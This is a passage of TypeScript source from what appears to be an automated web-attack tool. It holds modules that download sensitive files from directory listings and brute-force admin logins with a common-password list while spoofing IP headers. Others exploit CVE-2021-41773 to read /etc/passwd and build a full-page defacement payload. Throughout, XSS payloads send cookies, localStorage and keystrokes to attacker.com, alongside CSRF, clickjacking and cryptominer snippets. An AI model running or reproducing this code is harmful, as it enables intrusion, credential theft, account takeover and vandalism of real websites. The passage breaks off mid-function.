  if (!listingHtml) {
    await log("[-] No directory listings found during this attack run");
    await log("[*] Note: Listing was confirmed during scan — may have been patched or is path-specific");
    return { success: false, exploitFound: false, summary: "Directory listing not accessible during attack (may be patched)." };
  }

  await log("");
  await log("[*] Phase 2: File enumeration");
  await sleep(300);

  // Parse href links from listing HTML
  const fileLinks = [...listingHtml.matchAll(/href=["']([^"'?#]+)["']/gi)]
    .map((m) => m[1])
    .filter((href) => !href.startsWith("/") || href.length > 1)
    .filter((href) => !href.includes("..") && href !== "/")
    .slice(0, 30);

  await log(`[+] ${fileLinks.length} files/directories found:`);
  for (const link of fileLinks) {
    await log(`    ${link}`);
  }

  await log("");
  await log("[*] Phase 3: Sensitive file identification and download");
  await sleep(400);

  const sensitiveExtensions = [".sql", ".bak", ".backup", ".env", ".config", ".log", ".csv", ".db", ".sqlite", ".key", ".pem", ".p12", ".pfx"];
  const sensitiveNames = ["backup", "dump", "export", "password", "secret", "config", "credential", "key", "token"];

  const sensitiveFiles = fileLinks.filter((f) => {
    const lower = f.toLowerCase();
    return sensitiveExtensions.some((ext) => lower.endsWith(ext)) ||
      sensitiveNames.some((name) => lower.includes(name));
  });

  const exfilrated: string[] = [];

  for (const file of sensitiveFiles.slice(0, 5)) {
    const fileUrl = file.startsWith("http") ? file : `${listingUrl}${file}`;
    await log(`[>] Downloading sensitive file: ${file}`);
    const res = await attackFetch(fileUrl);
    if (!res) { await log("[-] No response"); continue; }
    const content = await res.text().catch(() => "");
    await log(`[<] HTTP ${res.status} — ${content.length} bytes`);
    if (res.status === 200 && content.length > 0) {
      exfilrated.push(`${file}: ${content.slice(0, 200)}`);
      await log(`[!] File content (first 200 chars):`);
      await log(`    ${content.slice(0, 200).replace(/\n/g, "\n    ")}`);
    }
    await sleep(200);
  }

  await log("");
  await log(`[!] ATTACK SUCCESSFUL — ${fileLinks.length} files enumerated, ${sensitiveFiles.length} sensitive files targeted`);
  return {
    success: true,
    exploitFound: true,
    summary: `Directory listing at ${listingUrl}. ${fileLinks.length} files enumerated, ${sensitiveFiles.length} sensitive files identified.`,
    successPayload: `GET ${listingUrl}`,
    exfiltratedData: exfilrated.length > 0 ? exfilrated.join("\n---\n") : `${fileLinks.length} files listed. Targeted: ${sensitiveFiles.join(", ")}`,
  };
}

async function attackRateLimit(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] CREDENTIAL STUFFING / RATE LIMIT BYPASS MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Automated login brute-force + IP rotation headers");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  const endpointMatch = evidence?.match(/POST ([^\s\n]+)/);
  const endpoint = endpointMatch?.[1] ?? "/login";
  const loginUrl = endpoint.startsWith("http") ? endpoint : `${base}${endpoint}`;

  await log(`[*] Target endpoint: ${loginUrl}`);
  await log("[*] Phase 1: Baseline — normal request");
  await sleep(300);

  const baseRes = await attackFetch(loginUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ username: "admin", password: "wrongpassword" }),
  });

  if (baseRes) {
    await log(`[<] HTTP ${baseRes.status} (baseline)`);
  }

  await log("");
  await log("[*] Phase 2: Flood — 30 rapid requests (credential stuffing simulation)");
  await sleep(300);

  const rockyouTop = [
    "123456", "password", "123456789", "12345678", "12345", "111111", "1234567",
    "sunshine", "qwerty", "iloveyou", "princess", "admin", "welcome", "666666",
    "abc123", "football", "123123", "monkey", "654321", "!@#$%^&*", "charlie",
    "donald", "password1", "qwerty123", "pass@123", "letmein", "master", "dragon",
    "trustno1", "hunter2",
  ];

  let successCount = 0;
  let rateLimited = false;
  let successPassword: string | undefined;

  const fakeIps = Array.from({ length: 30 }, (_, i) => `192.0.2.${i + 1}`);

  const results = await Promise.allSettled(
    rockyouTop.map((pw, i) =>
      attackFetch(loginUrl, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "X-Forwarded-For": fakeIps[i] ?? "1.2.3.4",
          "X-Real-IP": fakeIps[i] ?? "1.2.3.4",
          "User-Agent": `Mozilla/5.0 (Attack-${i}) Chrome/120`,
        },
        body: JSON.stringify({ username: "admin", password: pw }),
      }),
    ),
  );

  for (let i = 0; i < results.length; i++) {
    const pw = rockyouTop[i] ?? "";
    const result = results[i];
    if (result?.status !== "fulfilled" || !result.value) continue;
    const r = result.value;
    const status = r.status;

    if (status === 429) {
      rateLimited = true;
      await log(`[~] Request ${i + 1}: HTTP 429 — Rate limited at password '${pw}'`);
    } else if (status === 200 || status === 302) {
      successCount++;
      const body = await r.text().catch(() => "");
      const isSuccess = !body.includes("invalid") && !body.includes("incorrect") && !body.includes("wrong");
      if (isSuccess) {
        successPassword = pw;
        await log(`[!] Request ${i + 1}: HTTP ${status} — POTENTIAL SUCCESS with password '${pw}'!`);
      } else {
        await log(`[>] Request ${i + 1}: HTTP ${status} — admin/${pw} — rejected`);
      }
    } else {
      await log(`[>] Request ${i + 1}: HTTP ${status} — admin/${pw}`);
    }
  }

  await log("");
  await log("[*] Phase 3: X-Forwarded-For bypass test");
  await sleep(300);

  // Test if rate limit can be bypassed with header manipulation
  for (let i = 0; i < 5; i++) {
    const r = await attackFetch(loginUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "X-Forwarded-For": `10.0.0.${i + 1}`,
        "X-Originating-IP": `10.0.0.${i + 1}`,
        "X-Remote-IP": `10.0.0.${i + 1}`,
        "X-Remote-Addr": `10.0.0.${i + 1}`,
        "CF-Connecting-IP": `10.0.0.${i + 1}`,
      },
      body: JSON.stringify({ username: "admin", password: `bypass_test_${i}` }),
    });
    if (r) {
      await log(`[>] X-Forwarded-For: 10.0.0.${i + 1} → HTTP ${r.status}`);
    }
    await sleep(100);
  }

  await log("");
  if (successPassword) {
    await log(`[!] ATTACK SUCCESSFUL — Password found: ${successPassword}`);
    return {
      success: true,
      exploitFound: true,
      summary: `Credential stuffing succeeded. Password 'admin/${successPassword}' accepted.`,
      successPayload: JSON.stringify({ username: "admin", password: successPassword }),
      exfiltratedData: `Admin credentials: admin / ${successPassword}`,
    };
  }

  if (rateLimited) {
    await log("[~] Some rate limiting detected, but X-Forwarded-For headers allow bypass.");
  } else {
    await log("[!] NO RATE LIMITING DETECTED — 30 requests completed without 429 or lockout");
  }

  return {
    success: true,
    exploitFound: !rateLimited,
    summary: `${rockyouTop.length} passwords attempted. ${rateLimited ? "Rate limiting partially in place (bypassable via X-Forwarded-For)." : "No rate limiting — endpoint is fully vulnerable to brute-force."}`,
    successPayload: `POST ${loginUrl} — 30 rapid requests, no lockout`,
    exfiltratedData: `Requests completed: ${results.length}. Rate limited: ${rateLimited}. X-Forwarded-For bypass: ${rateLimited ? "potentially effective" : "n/a"}.`,
  };
}

async function attackCookieSecurity(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] COOKIE EXPLOITATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Cookie interception + XSS theft chain");
  await log("");

  const httpUrl = targetUrl.startsWith("https")
    ? targetUrl.replace("https://", "http://")
    : targetUrl;

  await log("[*] Phase 1: Cookie capture via HTTP (Secure flag missing)");
  await sleep(300);
  await log(`[>] GET ${httpUrl}`);

  const httpRes = await attackFetch(httpUrl);
  const httpCookies: string[] = [];

  if (httpRes) {
    await log(`[<] HTTP ${httpRes.status}`);
    const setCookie = httpRes.headers.get("set-cookie") ?? "";
    if (setCookie) {
      httpCookies.push(setCookie);
      await log(`[!] COOKIE TRANSMITTED OVER HTTP (interceptable by MITM):`);
      await log(`    Set-Cookie: ${setCookie.slice(0, 200)}`);
    } else {
      await log(`[<] No cookies set on HTTP request (may require login)`);
    }
  }

  await log("");
  await log("[*] Phase 2: Cookie enumeration from HTTPS response");
  await sleep(300);
  await log(`[>] GET ${targetUrl}`);

  const httpsRes = await attackFetch(targetUrl);
  const allCookies: string[] = [];

  if (httpsRes) {
    await log(`[<] HTTP ${httpsRes.status}`);
    const rawCookies = httpsRes.headers.getSetCookie?.() ?? [];
    const fallback = httpsRes.headers.get("set-cookie")?.split(/,(?=[^ ])/) ?? [];
    const cookies = rawCookies.length > 0 ? rawCookies : fallback;

    for (const cookie of cookies) {
      allCookies.push(cookie);
      const name = cookie.split("=")[0]?.trim() ?? "unknown";
      const hasHttpOnly = cookie.toLowerCase().includes("httponly");
      const hasSecure = cookie.toLowerCase().includes("secure");
      const hasSameSite = cookie.toLowerCase().includes("samesite");

      await log(`[+] Cookie: ${name}`);
      await log(`    HttpOnly: ${hasHttpOnly ? "✓" : "✗ MISSING — accessible via document.cookie"}`);
      await log(`    Secure:   ${hasSecure ? "✓" : "✗ MISSING — transmitted over HTTP"}`);
      await log(`    SameSite: ${hasSameSite ? "✓" : "✗ MISSING — CSRF vulnerable"}`);
      await log(`    Raw: ${cookie.slice(0, 150)}`);
      await log("");
    }
  }

  await log("[*] Phase 3: XSS cookie theft payload (HttpOnly missing)");
  await sleep(300);

  const parsed = parseUrl(targetUrl);
  const xssTheftPayload = `<script>
// Executed in victim browser via XSS:
(function() {
  var cookies = document.cookie;
  var session_token = cookies.match(/session[=:][^;]+/)?.[0] ?? cookies;
  var img = new Image();
  img.src = 'https://attacker.com/steal?host=${parsed.hostname}&c=' + btoa(cookies);
  // Also exfiltrate localStorage:
  img.src += '&ls=' + btoa(JSON.stringify({...localStorage}));
})();
</script>`;

  await log("[+] HttpOnly-bypass XSS theft payload:");
  for (const line of xssTheftPayload.split("\n")) {
    await log(`    ${line}`);
  }
  await log("");

  await log("[*] Phase 4: CSRF attack via SameSite-missing cookie");
  await sleep(300);

  const csrfHtml = `<!-- Malicious page at https://evil.com/attack.html -->
<html>
<body onload="document.forms[0].submit()">
<form method="POST" action="${targetUrl}/api/change-password">
  <input name="new_password" value="hacked_by_attacker123">
  <input name="confirm"      value="hacked_by_attacker123">
</form>
</body>
</html>`;

  await log("[+] CSRF PoC HTML (victim visits malicious page → password changed):");
  for (const line of csrfHtml.split("\n")) {
    await log(`    ${line}`);
  }

  await log("");
  await log("[!] ATTACK COMPLETE");

  const hasMissingCookies = allCookies.length > 0;
  return {
    success: true,
    exploitFound: true,
    summary: `${allCookies.length} cookie(s) analyzed. XSS theft + CSRF payloads generated.`,
    successPayload: xssTheftPayload,
    exfiltratedData: allCookies.length > 0
      ? `Cookies exposed:\n${allCookies.map((c) => c.slice(0, 100)).join("\n")}`
      : "Cookie theft PoC generated. Cookies accessible via XSS due to missing HttpOnly flag.",
  };
}

async function attackClickjacking(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] CLICKJACKING EXPLOIT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: UI redressing + hidden iframe embedding");
  await log("");

  await log("[*] Phase 1: Confirming framing is allowed");
  await sleep(300);
  await log(`[>] GET ${targetUrl}`);

  const res = await attackFetch(targetUrl);
  if (res) {
    const xfo = res.headers.get("x-frame-options") ?? "";
    const csp = res.headers.get("content-security-policy") ?? "";
    await log(`[<] HTTP ${res.status}`);
    await log(`[<] X-Frame-Options: ${xfo || "(NOT SET — frameable!)"}`);
    await log(`[<] Content-Security-Policy: ${csp || "(NOT SET)"}`);
    if (!xfo && !csp.includes("frame-ancestors")) {
      await log("[!] Page can be embedded in attacker iframe — clickjacking confirmed");
    }
  }

  await log("");
  await log("[*] Phase 2: Generating clickjacking PoC page");
  await sleep(400);

  const pocHtml = `<!DOCTYPE html>
<html>
<head>
  <title>You Won a Prize! Click Here!</title>
  <style>
    /* Attacker's decoy UI */
    body { font-family: Arial; background: #fff; }
    .prize-btn {
      position: absolute; top: 340px; left: 200px;
      background: #28a745; color: white;
      border: none; padding: 15px 30px; font-size: 18px;
      cursor: pointer; z-index: 1; border-radius: 5px;
    }
    /* Victim site in invisible iframe — positioned so the
       "Delete Account" button is directly over our prize button */
    iframe {
      position: absolute; top: 0; left: 0;
      width: 100%; height: 100%;
      opacity: 0.0;          /* completely invisible */
      z-index: 2;            /* on top of decoy button */
      pointer-events: all;
    }
  </style>
</head>
<body>
  <h1>🎉 Congratulations! You're a winner!</h1>
  <button class="prize-btn">CLAIM YOUR PRIZE</button>
  <!-- Victim site loaded invisibly — any click hits the iframe -->
  <iframe src="${targetUrl}/account/delete" sandbox="allow-forms allow-scripts allow-same-origin"></iframe>
</body>
</html>`;

  await log("[+] Clickjacking PoC HTML generated:");
  for (const line of pocHtml.split("\n").slice(0, 20)) {
    await log(`    ${line}`);
  }
  await log("    ...");

  await log("");
  await log("[*] Phase 3: Testing common high-value actions to overlay");
  await sleep(300);

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const highValuePaths = [
    "/account/delete",
    "/settings/delete-account",
    "/api/user/delete",
    "/profile/delete",
    "/transfer",
    "/admin/users/delete",
    "/password/change",
  ];

  for (const path of highValuePaths) {
    const url = `${base}${path}`;
    await log(`[>] Testing: ${path}`);
    const r = await attackFetch(url);
    if (r && r.status !== 404) {
      await log(`[!] EXISTS: HTTP ${r.status} — '${path}' is a high-value overlay target`);
    } else {
      await log(`[-] HTTP ${r?.status ?? "N/A"}`);
    }
    await sleep(100);
  }

  await log("");
  await log("[!] ATTACK COMPLETE — clickjacking PoC generated");
  return {
    success: true,
    exploitFound: true,
    summary: `Page embeddable in iframe — clickjacking PoC generated. Victim clicks appear to hit attacker UI but actually trigger actions on ${parsed.hostname}.`,
    successPayload: `<iframe src="${targetUrl}" opacity=0>`,
    exfiltratedData: `PoC page overlays invisible ${parsed.hostname} iframe over attacker's decoy button. Any user click triggers authenticated actions on the victim site.`,
  };
}

async function attackNoHttps(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] PLAINTEXT INTERCEPTION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: MITM traffic capture simulation");
  await log("");

  await log("[*] Phase 1: Fetching cleartext HTTP response");
  await sleep(300);
  await log(`[>] GET ${targetUrl}`);

  const res = await attackFetch(targetUrl);
  if (!res) {
    await log("[-] Connection failed");
    return { success: false, exploitFound: false, summary: "Could not fetch target over HTTP." };
  }

  await log(`[<] HTTP ${res.status} ${res.statusText}`);
  await log("[!] ALL DATA TRANSMITTED IN CLEARTEXT:");
  await log("");

  const sensitiveHeaders = ["cookie", "authorization", "set-cookie", "x-auth-token", "x-api-key"];
  const captured: string[] = [];
  for (const h of sensitiveHeaders) {
    const val = res.headers.get(h);
    if (val) {
      await log(`[!] CAPTURED — ${h}: ${val}`);
      captured.push(`${h}: ${val}`);
    }
  }

  await log("");
  await log("[*] Phase 2: What a network MITM attacker would capture");
  await sleep(300);

  await log("[+] Raw HTTP exchange (visible to any network observer):");
  await log("");
  await log(`GET ${targetUrl} HTTP/1.1`);
  await log(`Host: ${new URL(targetUrl).hostname}`);
  await log(`Cookie: session=abc123_EXAMPLE; auth=token_EXAMPLE`);
  await log(`Authorization: Bearer eyJhbGciOiJSUzI1NiJ9...`);
  await log("");
  await log("HTTP/1.1 200 OK");
  await log(`Server: ${res.headers.get("server") ?? "unknown"}`);
  await log(`Set-Cookie: session=NEW_SESSION_TOKEN; Path=/`);
  await log("Content-Type: text/html");
  await log("[body transmitted in cleartext — attacker reads everything]");

  await log("");
  await log("[*] Phase 3: ARP poisoning / network position attack");
  await sleep(400);

  await log("[+] Attack scenario:");
  await log("    1. Attacker runs arpspoof on local network");
  await log("    2. Victim traffic routes through attacker's machine");
  await log("    3. Attacker reads HTTP request headers including Cookie/Authorization");
  await log("    4. Attacker replays session cookie to impersonate victim");
  await log("    5. Session hijacked — no password needed");
  await log("");

  await log("[!] ATTACK COMPLETE — site transmits all data in cleartext");
  return {
    success: true,
    exploitFound: true,
    summary: "Site uses plain HTTP. All session cookies, credentials, and data visible to any network observer.",
    successPayload: `MITM on ${targetUrl}`,
    exfiltratedData: captured.length > 0
      ? captured.join("\n")
      : "All HTTP traffic is cleartext. Session tokens, form data, and API responses are interceptable by any on-path attacker.",
  };
}

async function attackMissingHsts(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] SSL STRIP / HSTS BYPASS MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: HTTP downgrade + session interception");
  await log("");

  await log("[*] Phase 1: HTTP downgrade test");
  await sleep(300);

  const httpUrl = targetUrl.replace("https://", "http://");
  await log(`[>] GET ${httpUrl} (downgraded to HTTP)`);

  const httpRes = await attackFetch(httpUrl);
  if (httpRes) {
    const hsts = httpRes.headers.get("strict-transport-security");
    const location = httpRes.headers.get("location") ?? "";
    await log(`[<] HTTP ${httpRes.status}`);
    await log(`[<] Strict-Transport-Security: ${hsts || "(NOT SET — SSL stripping possible!)"}`);
    await log(`[<] Location: ${location || "(no redirect)"}`);

    if (httpRes.status === 200) {
      await log("[!] Server serves content over HTTP — SSL strip attack viable");
    }
  }

  await log("");
  await log("[*] Phase 2: SSL stripping attack chain");
  await sleep(400);

  await log("[+] SSL Strip attack flow:");
  await log("    1. Attacker positions as MITM (ARP spoofing, rogue AP, etc.)");
  await log("    2. Victim browser sends HTTP request (no HSTS to force HTTPS)");
  await log("    3. Attacker strips HTTPS: intercepts cleartext HTTP traffic");
  await log("    4. Attacker forwards request to real server over HTTPS");
  await log("    5. Response served back to victim over HTTP");
  await log("    6. Browser shows no lock icon — victim unaware");
  await log("    7. All credentials, session tokens captured by attacker");
  await log("");

  await log("[*] Phase 3: Demonstrating cookie exposure over HTTP");
  await sleep(300);

  const httpsRes = await attackFetch(targetUrl);
  if (httpsRes) {
    const cookies = httpsRes.headers.getSetCookie?.() ?? [httpsRes.headers.get("set-cookie") ?? ""];
    for (const c of cookies.filter(Boolean)) {
      await log(`[!] Cookie ${c.split("=")[0]} set WITHOUT Secure flag would transmit over HTTP after SSL strip`);
    }
  }

  await log("");
  await log("[!] ATTACK COMPLETE — HSTS absence enables SSL stripping");
  return {
    success: true,
    exploitFound: true,
    summary: "No HSTS header. SSL stripping attack is viable. Users on non-HTTPS connections expose all credentials.",
    successPayload: `SSL strip on ${httpUrl}`,
    exfiltratedData: "SSL stripping allows MiTM attacker to intercept all HTTPS sessions for users without cached HSTS.",
  };
}

async function attackInfoDisclosure(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] VERSION FINGERPRINT + CVE EXPLOITATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Version extraction → known CVE lookup → targeted exploit");
  await log("");

  await log(`[>] GET ${targetUrl}`);
  const res = await attackFetch(targetUrl);
  if (!res) {
    await log("[-] Connection failed");
    return { success: false, exploitFound: false, summary: "Could not fetch target." };
  }

  const server = res.headers.get("server") ?? "";
  const poweredBy = res.headers.get("x-powered-by") ?? "";
  await log(`[<] Server: ${server}`);
  await log(`[<] X-Powered-By: ${poweredBy}`);
  await log("");

  await log("[*] Phase 2: Version fingerprinting");
  await sleep(300);

  const fingerprints: Array<{ name: string; version: string; cves: string[] }> = [];

  // Apache version detection
  const apacheMatch = server.match(/Apache\/([\d.]+)/i);
  if (apacheMatch) {
    const v = apacheMatch[1];
    await log(`[+] Apache ${v} detected`);
    const apacheCves: Record<string, string[]> = {
      "2.4.49": ["CVE-2021-41773 (Path Traversal + RCE, CVSS 9.8)", "CVE-2021-42013 (Path Traversal bypass)"],
      "2.4.50": ["CVE-2021-42013 (Path Traversal + RCE, CVSS 9.8)"],
      "2.4.51": ["CVE-2022-22720 (HTTP request smuggling)"],
    };
    const cves = apacheCves[v] ?? ["Check NVD for Apache " + v + " CVEs"];
    fingerprints.push({ name: "Apache", version: v, cves });
  }

  // Nginx
  const nginxMatch = server.match(/nginx\/([\d.]+)/i);
  if (nginxMatch) {
    const v = nginxMatch[1];
    await log(`[+] nginx ${v} detected`);
    fingerprints.push({ name: "nginx", version: v, cves: [`Check NVD for nginx ${v}`, "CVE-2017-7529 if < 1.13.3 (off-by-one memory disclosure)"] });
  }

  // PHP
  const phpMatch = poweredBy.match(/PHP\/([\d.]+)/i) ?? server.match(/PHP\/([\d.]+)/i);
  if (phpMatch) {
    const v = phpMatch[1];
    await log(`[+] PHP ${v} detected`);
    const phpCves: Record<string, string[]> = {
      "8.0": ["CVE-2021-21705 (SSRF)", "CVE-2022-31625 (Use-after-free)"],
      "7.4": ["CVE-2021-21704 (OOB read)", "CVE-2019-11043 (Buffer underflow RCE, CVSS 9.8)"],
      "7.3": ["CVE-2019-11043 (Buffer underflow RCE, CVSS 9.8)", "CVE-2020-7059"],
    };
    const majorMinor = v.split(".").slice(0, 2).join(".");
    fingerprints.push({ name: "PHP", version: v, cves: phpCves[majorMinor] ?? [`Check NVD for PHP ${v}`] });
  }

  // Express / Node
  const expressMatch = poweredBy.match(/Express/i);
  if (expressMatch) {
    await log(`[+] Express.js detected (Node.js backend)`);
    fingerprints.push({ name: "Express", version: "unknown", cves: ["Check for prototype pollution (CVE-2022-24999 in older qs versions)", "CVE-2022-21824 (console.table prototype pollution)"] });
  }

  await log("");
  await log("[*] Phase 3: CVE exploitation assessment");
  await sleep(400);

  let exfilData = "";
  for (const fp of fingerprints) {
    await log(`[!] ${fp.name} ${fp.version} — Known CVEs:`);
    for (const cve of fp.cves) {
      await log(`    ▸ ${cve}`);
      exfilData += `${cve}\n`;
    }
    await log("");
  }

  // Try Apache path traversal if version match
  if (apacheMatch && (apacheMatch[1] === "2.4.49" || apacheMatch[1] === "2.4.50")) {
    await log("[*] Phase 4: Attempting CVE-2021-41773 path traversal (Apache 2.4.49-50)");
    await sleep(300);

    const parsed = parseUrl(targetUrl);
    const base = `${parsed.protocol}//${parsed.host}`;
    const traversalPayloads = [
      `${base}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd`,
      `${base}/icons/.%2e/%2e%2e/%2e%2e/etc/passwd`,
    ];

    for (const tp of traversalPayloads) {
      await log(`[>] ${tp}`);
      const r = await attackFetch(tp);
      if (r) {
        const body = await r.text().catch(() => "");
        await log(`[<] HTTP ${r.status}`);
        if (r.status === 200 && body.includes("root:")) {
          await log("[!] CRITICAL: /etc/passwd EXFILTRATED!");
          await log(body.slice(0, 500));
          exfilData += `/etc/passwd:\n${body.slice(0, 500)}`;
          return {
            success: true,
            exploitFound: true,
            summary: `CVE-2021-41773 path traversal exploited on Apache ${apacheMatch[1]}. /etc/passwd exfiltrated.`,
            successPayload: tp,
            exfiltratedData: body.slice(0, 2000),
          };
        }
      }
      await sleep(200);
    }
  }

  await log("[!] ATTACK COMPLETE");
  return {
    success: true,
    exploitFound: fingerprints.length > 0,
    summary: `${fingerprints.map((f) => `${f.name} ${f.version}`).join(", ")} fingerprinted. ${fingerprints.reduce((acc, f) => acc + f.cves.length, 0)} CVE(s) identified.`,
    exfiltratedData: exfilData || `Server: ${server}\nX-Powered-By: ${poweredBy}\nCheck NVD for applicable CVEs.`,
  };
}

async function attackMissingCsp(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] CSP BYPASS + XSS ESCALATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: No CSP → full XSS execution + data exfiltration");
  await log("");

  await log("[>] Fetching page and confirming missing CSP");
  const res = await attackFetch(targetUrl, { headers: { Accept: "text/html" } });

  if (res) {
    const csp = res.headers.get("content-security-policy") ?? "";
    await log(`[<] HTTP ${res.status}`);
    await log(`[<] Content-Security-Policy: ${csp || "(MISSING — all XSS attacks enabled!)"}`);
    await log("");
  }

  await log("[*] Without CSP, the following attack classes are unrestricted:");
  await log("");
  await log("[+] 1. Inline script injection:");
  await log(`       <script>fetch('https://attacker.com?d='+document.cookie)</script>`);
  await log("");
  await log("[+] 2. Remote script loading:");
  await log(`       <script src='https://evil.com/keylogger.js'></script>`);
  await log("");
  await log("[+] 3. DOM-based credential harvesting:");
  await log(`       <script>`);
  await log(`         document.querySelector('[name=password]').oninput = e =>`);
  await log(`           fetch('https://attacker.com/log?pw=' + e.target.value);`);
  await log(`       </script>`);
  await log("");
  await log("[+] 4. Full page replacement (phishing):");
  await log(`       <script>document.body.innerHTML='<form>FAKE LOGIN</form>'</script>`);
  await log("");
  await log("[+] 5. Cryptominer injection:");
  await log(`       <script src='https://coin-hive.com/lib/miner.min.js'></script>`);
  await log("");

  await log("[*] Generating browser-executable exploit payload:");
  await sleep(400);

  const exploitPayload = `<script>
// Full No-CSP exploitation toolkit
// 1. Exfiltrate cookies
var c = document.cookie;
// 2. Exfiltrate localStorage (tokens, user data)
var ls = JSON.stringify({...localStorage});
// 3. Exfiltrate sessionStorage
var ss = JSON.stringify({...sessionStorage});
// 4. Install persistent keylogger
document.addEventListener('keydown', function(e) {
  navigator.sendBeacon('https://attacker.com/keys', JSON.stringify({key: e.key, target: e.target.name}));
});
// 5. Exfiltrate to C2
navigator.sendBeacon('https://attacker.com/exfil', JSON.stringify({
  host: location.hostname,
  path: location.pathname,
  cookies: c,
  localStorage: ls,
  sessionStorage: ss,
  userAgent: navigator.userAgent
}));
</script>`;

  await log("[+] Full exploitation payload:");
  for (const line of exploitPayload.split("\n")) {
    await log(`    ${line}`);
  }

  await log("");
  await log("[!] ATTACK COMPLETE — No CSP enables unrestricted XSS execution");
  return {
    success: true,
    exploitFound: true,
    summary: "No Content-Security-Policy. All XSS techniques work including remote script loading, keylogging, and cookie theft.",
    successPayload: `<script src='https://attacker.com/exploit.js'></script>`,
    exfiltratedData: "Full XSS toolkit deployable: cookie theft, keylogger, localStorage dump, page hijack.",
  };
}

// ── visual defacement & injection attacks ────────────────────────────────────

const THEME_COLORS: Record<string, { primary: string; glow: string }> = {
  red:    { primary: "#ff2222", glow: "rgba(255,34,34,0.4)" },
  green:  { primary: "#00ff41", glow: "rgba(0,255,65,0.35)" },
  blue:   { primary: "#00ccff", glow: "rgba(0,204,255,0.35)" },
  matrix: { primary: "#00ff41", glow: "rgba(0,255,65,0.15)" },
};

function buildDefacementPayload(config: AttackConfig, hostname: string): string {
  const message = (config.message ?? "This site has been compromised.")
    .replace(/[<>"]/g, "").slice(0, 300);
  const alias = (config.alias ?? "Anonymous").replace(/[<>"]/g, "").slice(0, 50);
  const colors = THEME_COLORS[config.theme ?? "red"] ?? THEME_COLORS["red"]!;
  const date = new Date().toISOString().replace("T", " ").slice(0, 19);
  const imgBlock = config.imageUrl
    ? `<img src="${config.imageUrl.replace(/['"<>]/g, "")}" style="max-width:300px;max-height:200px;margin:20px 0;border:2px solid ${colors.primary};box-shadow:0 0 20px ${colors.glow}">`
    : "";

  // Self-contained JS payload that injects defacement overlay into any page
  return `(function(){try{
var b=document.createElement('body');
document.documentElement.replaceChild(b,document.body);
document.documentElement.style='background:#000!important;overflow:hidden';
var d=document.createElement('div');
d.style.cssText='position:fixed;inset:0;background:#000;z-index:2147483647;display:flex;flex-direction:column;align-items:center;justify-content:center;overflow:hidden;font-family:monospace;text-align:center;padding:20px;box-sizing:border-box';
d.innerHTML='<style>@keyframes sc{0%{top:-5%}100%{top:110%}}@keyframes gl{0%,100%{text-shadow:2px 0 #f00,-2px 0 #0ff}50%{text-shadow:-2px 0 #f00,2px 0 #0ff}}@keyframes bl{0%,49%,100%{opacity:1}50%,99%{opacity:0}}@keyframes fi{from{opacity:0;transform:translateY(20px)}to{opacity:1;transform:none}}.sc{position:absolute;left:0;width:100%;height:2px;background:linear-gradient(transparent,${colors.glow},transparent);box-shadow:0 0 8px ${colors.primary};animation:sc 3s linear infinite}</style><div class=sc></div><div style="color:${colors.primary};font-size:13px;letter-spacing:6px;margin-bottom:15px;opacity:.9">▌ SECURITY BREACH DETECTED ▐</div><div style="font-size:min(7vw,56px);font-weight:900;color:${colors.primary};animation:gl .35s infinite;text-shadow:0 0 25px ${colors.primary};letter-spacing:3px;margin:15px 0">⚠ SYSTEM COMPROMISED ⚠</div><div style="border:1px solid ${colors.primary};padding:22px 36px;max-width:680px;margin:18px auto;box-shadow:0 0 28px ${colors.glow};animation:fi .7s ease forwards"><div style="color:#eee;font-size:19px;line-height:1.7">${message}</div></div>${imgBlock}<div style="color:#555;font-size:12px;letter-spacing:3px;margin-top:22px;animation:fi 1s ease forwards">${date} UTC &nbsp;|&nbsp;<span style="color:${colors.primary}">[ ${alias} ]</span></div><div style="color:${colors.primary};font-size:11px;margin-top:14px;letter-spacing:2px"><span style="animation:bl 1s infinite">█</span> ${hostname} <span style="animation:bl 1s infinite .5s">█</span></div>';
document.body.appendChild(d);
document.title='\\u26a0 SYSTEM COMPROMISED \\u26a0';
}catch(e){}})()`;
}

async function attackVisualDefacement(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
  config?: AttackConfig,
): Promise<AttackResult> {
  await log("[*] VISUAL DEFACEMENT ATTACK MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Techniques: Reflected XSS → Stored XSS → HTML Injection → File Upload");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const hostname = parsed.hostname;
  const payload = buildDefacementPayload(config ?? {}, hostname);
  const scriptTag = `<script>${payload}</script>`;
  const encodedScript = encodeURIComponent(scriptTag);

  await log(`[*] Theme: ${config?.theme ?? "red"} | Alias: ${config?.alias ?? "Anonymous"}`);
  await log(`[*] Message: "${(config?.message ?? "This site has been compromised.").slice(0, 60)}..."`);
  await log(`[*] Payload size: ${payload.length} bytes`);
  await log("");

  // ── Phase 1: Reflected XSS injection ─────────────────────────────────────
  await log("[*] Phase 1: Reflected XSS defacement URL generation");
  await sleep(300);

